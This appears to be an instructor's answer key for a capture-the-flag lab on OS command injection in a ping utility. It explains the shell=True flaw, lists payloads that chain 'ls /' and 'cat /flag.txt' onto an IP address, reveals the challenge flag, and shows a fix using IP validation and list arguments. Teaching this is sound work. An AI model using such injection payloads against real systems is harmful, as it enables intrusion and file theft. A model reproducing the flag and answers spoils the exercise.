# Solution (instructor only - do not share)

**Vulnerability:** OS command injection. The `host` field is inserted into
`ping -c 2 {host}` and executed with `shell=True`.

**Exploit:** enter one of these in the input box:
```
127.0.0.1; ls /
127.0.0.1; cat /flag.txt
```
(`&&`, `|`, `$(...)` also work.)

**Flag:** `flag{c0mm4nd_1nj3ct10n_p1ng_pwn3d}`

**Fix:** never use `shell=True` with user input; validate the host and pass
arguments as a list:
```python
import ipaddress
ipaddress.ip_address(host)            # raises if not a valid IP
subprocess.run(["ping", "-c", "2", host], capture_output=True, text=True)
```
